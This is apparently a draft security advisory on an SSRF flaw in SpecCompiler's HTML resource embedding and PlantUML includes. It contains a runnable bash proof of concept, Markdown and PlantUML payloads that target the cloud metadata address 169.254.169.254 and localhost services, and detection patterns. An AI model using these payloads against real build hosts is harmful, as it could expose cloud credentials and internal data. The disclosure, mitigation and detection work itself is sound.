# Security Advisory — Server-Side Request Forgery (SSRF) via remote resource fetching in SpecCompiler

![CWE-918](https://img.shields.io/badge/CWE--918-555555?style=flat-square) ![SSRF](https://img.shields.io/badge/SSRF-orange?style=flat-square) ![Severity Low](https://img.shields.io/badge/SEVERITY-Low-green?style=flat-square&labelColor=555555) ![Status Draft](https://img.shields.io/badge/STATUS-Draft%20%7C%20pending%20vendor%20contact-lightgrey?style=flat-square)

> **Publication date:** [DD/MM/YYYY]
> **Last updated:** [DD/MM/YYYY]
> **Severity:** Low
> **CVSS:** 4.3 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N`
> **CWE:** CWE-918 — Server-Side Request Forgery (SSRF)
> **Status:** Draft — pending vendor contact; CVE not yet requested
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

When it produces HTML, SpecCompiler asks Pandoc to embed page resources (`html5.embed_resources` → `--embed-resources`, with an optional `--resource-path`; `src/infra/process/pandoc_cli.lua:158-162` and `src/core/config.lua:158-159`). Pandoc then fetches every resource referenced by the document, including remote URLs embedded in untrusted Markdown such as `![x](http://169.254.169.254/latest/meta-data/)`. In addition, PlantUML floats are rendered by PlantUML (`models/default/types/floats/plantuml.lua`), which honours `!include`/`!includeurl` directives that can pull remote URLs during rendering. Because these values are driven by untrusted documents (and, for the embed/resource settings, by `project.yaml`), a victim who builds the project can be induced to make outbound requests from their machine to attacker-chosen or internal-only endpoints — a server-side request forgery in the build process. The impact is limited to information disclosure (the fetched content is embedded into the generated document), so the finding is rated Low. The primitive was reproduced in the lab: the build issued a request to a local listener and the response was embedded as a `data:` URI.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `pandoc_cli.lua` / `config.lua` / `plantuml.lua` code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `src/infra/process/pandoc_cli.lua` (HTML `--embed-resources`/`--resource-path`), `src/core/config.lua` (`html5.embed_resources`, `html5.resource_path`), `models/default/types/floats/plantuml.lua` (PlantUML rendering of `!include`/`!includeurl`)
- **Access vector:** network — the build process makes outbound requests to URLs referenced by untrusted documents/configuration
- **Unaffected:** not assessed

## 3. Vulnerability description

For HTML output, `config.lua` reads `html5.embed_resources` and `html5.resource_path` from the project metadata, and `pandoc_cli.lua` forwards them to Pandoc as `--embed-resources` and `--resource-path=…`. With `--embed-resources`, Pandoc resolves and downloads every resource the document references and inlines it into the generated page. A Markdown document containing an image or link to a remote URL (for example `![x](http://169.254.169.254/latest/meta-data/)`) therefore causes the build process to fetch that URL from the victim's machine, and the fetched bytes are embedded into the generated output. Separately, PlantUML floats pass the diagram body to PlantUML, which interprets `!include`/`!includeurl` and can fetch remote resources during rendering. No allow-list restricts the schemes or hosts that may be fetched, and no protection blocks link-local, loopback, or private address ranges.

Threat-model note: the fetch is gated on `html5.embed_resources` (not on by default). In the untrusted-project model used by the other advisories (the attacker ships `project.yaml` + `doc.md`), the attacker simply enables `embed_resources: true` themselves and adds the remote reference, so the vector is reliably triggerable; if only the document body is attacker-controlled, it additionally requires the victim to have enabled `embed_resources`. The PlantUML `!includeurl` path does not require `embed_resources`. Independently reproduced: `pandoc -f markdown -t html --embed-resources` fetched the remote URL and inlined the response as a `data:` URI.

### Required conditions

- **Authentication:** none.
- **Privilege:** none.
- **Access vector:** network — Pandoc/PlantUML make outbound requests during the local build.
- **User interaction:** required — the victim runs `specc build` on the untrusted document/configuration.
- **Configuration:** an HTML output with `html5.embed_resources` enabled, or a PlantUML float whose body contains an `!include`/`!includeurl`.

## 4. Impact

### Impact on confidentiality

Low. A resource fetched from an internal endpoint is embedded into the generated document and disclosed to whoever receives it.

### Impact on integrity

None directly. The build output is deterministic with respect to fetched content, but the fetch itself does not modify server-side state.

### Impact on availability

None directly.

## 5. Classification

### CVSS

- **CVSS 3.1:** 4.3 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N`
  - `AV:N` — the fetched resource is a remote URL.
  - `AC:L` — a single remote reference in the document is sufficient.
  - `PR:N` — no privileges.
  - `UI:R` — the victim must run the build on the untrusted document/configuration.
  - `S:U` — the request originates from the victim's build process.
  - `C:L/I:N/A:N` — limited confidentiality impact (embedded disclosure), no direct integrity or availability impact.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-918 — Server-Side Request Forgery (SSRF)

### CAPEC

- CAPEC-664 — Server Side Request Forgery

## 6. Exploitation scenario

1. The attacker prepares a Markdown document containing an image or reference to an internal or attacker-controlled URL, for example `![x](http://169.254.169.254/latest/meta-data/)`, or a PlantUML float containing `!includeurl http://127.0.0.1:8080/secret`.
2. The document is included in a project that generates an HTML output with resource embedding enabled.
3. The victim builds the project; Pandoc (or PlantUML) issues an outbound request to the referenced URL from the victim's machine.
4. The response is embedded into the generated HTML (for embedding) or otherwise influences the rendered output.
5. The attacker, receiving or reading the generated document, obtains the fetched content, exposing internal endpoints reachable from the build host.

## 7. Technical evidence

### Affected component (file:line)

- `src/infra/process/pandoc_cli.lua:158-162` (`append_html_options`) — forwards `--embed-resources` and `--resource-path` to Pandoc.
- `src/core/config.lua:158-159` — `html5.embed_resources` and `html5.resource_path` taken from project metadata.
- `models/default/types/floats/plantuml.lua` — diagram body passed to PlantUML, which interprets `!include`/`!includeurl`.

### Vulnerable code

`src/infra/process/pandoc_cli.lua:158-162` at commit `5a3129f0`:

```lua
    if format_config.embed_resources then
        table.insert(args, "--embed-resources")
    end
    if format_config.resource_path then
        table.insert(args, "--resource-path=" .. format_config.resource_path)
    end
```

`src/core/config.lua:158-159`:

```lua
            embed_resources = meta.html5.embed_resources,
            resource_path = meta.html5.resource_path and utils.stringify(meta.html5.resource_path) or nil,
```

Attacker-controlled Markdown:

```markdown
![x](http://169.254.169.254/latest/meta-data/)
```

Attacker-controlled PlantUML float body (secondary vector; PlantUML honours `!includeurl`):

```plantuml
@startuml
!includeurl http://127.0.0.1:8080/secret
@enduml
```

### Observed result

Building a project whose document references a remote URL made the build issue an outbound request; the local listener recorded it and the response was embedded:

```text
listener em http://127.0.0.1:8767
127.0.0.1 - - [...] "GET /probe.png HTTP/1.1" 200 -
>>> SSRF CONFIRMADO: o build buscou uma URL arbitrária
data:image/png;base64
>>> conteúdo remoto EMBUTIDO no documento (data: URI)
```

A packaged runner (`poc.sh`) reproduces the flow (it starts the listener, builds, and shows the request and the embedded `data:` URI).

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-14-embed-resources.png" alt="html5 embed_resources setting and remote reference in the source" width="420"></td>
    <td><img src="images/poc-14-ssrf-script.png" alt="poc.sh run: outbound request and embedded remote content" width="420"></td>
  </tr>
  <tr>
    <td align="center"><code>embed_resources: true</code> + remote image in <code>doc.md</code> (steps 1–2)</td>
    <td align="center">Packaged <code>poc.sh</code> run — outbound request and embedded <code>data:</code> URI (steps 3–4)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything in an isolated test machine or container.

> Before you start: this is a Linux/macOS `bash` walkthrough. The PoC needs **`python3`** (to run the local listener). After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-14-embed-resources.png` | Steps 1–2 (the `embed_resources: true` setting and the remote image in `doc.md`) |
| `images/poc-14-ssrf-script.png` | The packaged `poc.sh` run (steps 3–4: the outbound request in the listener log and the embedded `data:` URI) |

A packaged runner (`poc.sh`) performs all of the steps below.

### Step 0 — Tools and environment

```bash
python3 --version
export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD
```

**Expected result:** the Python version and the commit:
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 1 — Start a local "internal service" (the SSRF target) with a listener

```bash
W="$HOME/ssrf-poc"; rm -rf "$W"; mkdir -p "$W/listen" "$W/proj"

python3 - "$W/listen/probe.png" <<'PY'
import base64, sys
png = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")
open(sys.argv[1], "wb").write(png)
PY

( cd "$W/listen" && python3 -m http.server 8766 >"$W/listen.log" 2>&1 & echo $! > "$W/listen.pid" )
sleep 1
echo "listener em http://127.0.0.1:8766"
```

### Step 2 — Project with `embed_resources` + a remote resource

```bash
cd "$W/proj"
cat > project.yaml <<'YAML'
project:
  code: SSRF
  name: SSRF PoC
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: www/{spec_id}.html
html5:
  standalone: true
  embed_resources: true
YAML

printf '# SSRF PoC\n\n![x](http://127.0.0.1:8766/probe.png)\n' > doc.md

cat project.yaml
```

**Expected result:** `project.yaml` with `html5.embed_resources: true` and the document with the remote image.

### Step 3 — Run the build (this triggers the outbound request)

```bash
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null

sleep 1
echo "== listener log (request from the build) =="
grep -E "GET /probe" "$W/listen.log"
```

**Expected result:**
```text
127.0.0.1 - - [...] "GET /probe.png HTTP/1.1" 200 -
```

### Step 4 — Evidence of exfiltration (the remote content is embedded)

```bash
grep -o "data:image/png;base64" build/www/doc.html | head -1 && echo ">>> remote content embedded (data: URI)"
```

**Expected result:** `data:image/png;base64` — the response of the internal service is now inside the generated document.

> **Screenshot 1 (`images/poc-14-embed-resources.png`):** the `doc.md` with the remote image and the `project.yaml` with `embed_resources: true`.
>
> **Screenshot 2 (`images/poc-14-ssrf-script.png`):** the packaged `poc.sh` run — the `GET /probe.png` request recorded by the listener and the embedded `data:image/png;base64` URI in the generated document.

### Step 5 — Realistic SSRF targets (note)

```text
http://169.254.169.254/latest/meta-data/   # AWS/GCP instance metadata
http://127.0.0.1:6379/                     # local internal services
```

### Step 6 — Stop the listener and clean up

```bash
kill "$(cat "$W/listen.pid")" 2>/dev/null || true
rm -rf "$W"
```

**Expected result:** no output.

### Notes and limitations

- The fetch requires `html5.embed_resources` to be enabled (or a PlantUML float with an `!include`/`!includeurl`).
- Reachability of a given internal endpoint depends on network access from the build host.
- The impact is limited to information disclosure into the generated document.
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with `project.yaml` (HTML output) that enables `html5.embed_resources`.
2. Add a document containing a reference to a remote/internal URL, or a PlantUML float using `!includeurl`.
3. Run the build (or `poc.sh`).
4. Observe the outbound request during the build and the fetched content in the generated output.

## 10. Mitigation

- Do not enable `--embed-resources` for untrusted documents; restrict resource fetching to project-local paths.
- Treat remote URLs in documents as untrusted: allow-list schemes and hosts, and block loopback, link-local, and private ranges (`127.0.0.0/8`, `169.254.0.0/16`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, and IPv6 equivalents).
- For PlantUML, disable remote `!includeurl`/`!include` or render diagrams with network egress restricted (sandbox).
- Document that building untrusted documents may cause outbound requests, and run such builds with egress controls.

## 11. Fix

Recommended change: do not fetch remote resources for untrusted builds, and confine rendering.

```lua
-- When building untrusted documents, keep resource fetching local:
--   html5.embed_resources: false
-- and/or run the build with network egress restricted.
--
-- If remote fetching must be supported, resolve and allow-list the host
-- before invoking Pandoc/PlantUML, rejecting loopback/link-local/private ranges.
```

For PlantUML, invoke the renderer in an environment without outbound network access, or filter `!includeurl`/`!include` from diagram bodies before rendering.

### Implemented change

[to be completed]

## 12. Detection and indicators

- Outbound requests from the build host to link-local or private address ranges during a build.
- Markdown image/link targets or PlantUML `!includeurl` values pointing at non-local URLs.
- HTML output generated with `--embed-resources` from untrusted documents.

### Example log search

```bash
# Flag remote image/link targets in sources
grep -rnoE '!\[[^]]*\]\((https?|ftp)://[^)]*\)' --include=*.md . 2>/dev/null
# Flag PlantUML remote includes
grep -rnE '!includeurl|!include +https?://|!include +//' --include=*.md --include=*.puml . 2>/dev/null
```

## 13. Disclosure timeline

| Date | Event |
|------|-------|
| [DD/MM/YYYY] | Vulnerability identified and reproduced in an isolated lab |
| [DD/MM/YYYY] | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| [DD/MM/YYYY] | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Channel used:** [to be completed]
- **Date of first notification:** [DD/MM/YYYY]
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-918 — Server-Side Request Forgery (SSRF): https://cwe.mitre.org/data/definitions/918.html
- CAPEC-664 — Server Side Request Forgery: https://capec.mitre.org/data/definitions/664.html
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | [DD/MM/YYYY] | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com
